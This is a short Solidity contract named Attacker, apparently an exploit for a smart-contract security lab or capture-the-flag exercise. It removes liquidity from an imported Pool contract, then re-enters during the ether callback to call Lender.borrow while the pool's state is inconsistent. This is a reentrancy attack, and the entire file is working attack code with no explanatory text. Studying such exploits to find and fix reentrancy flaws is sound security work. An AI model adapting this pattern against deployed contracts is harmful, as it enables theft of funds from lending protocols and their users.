// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "./Pool.sol";
import "./Lender.sol";
contract Attacker {
    Pool public pool; Lender public lender; uint public collateral; bool done;
    constructor(address p,address l){pool=Pool(p);lender=Lender(payable(l));}
    function run(uint s) external { collateral=s; pool.remove(s); }
    receive() external payable { if(!done){ done=true; lender.borrow(collateral); } }
}
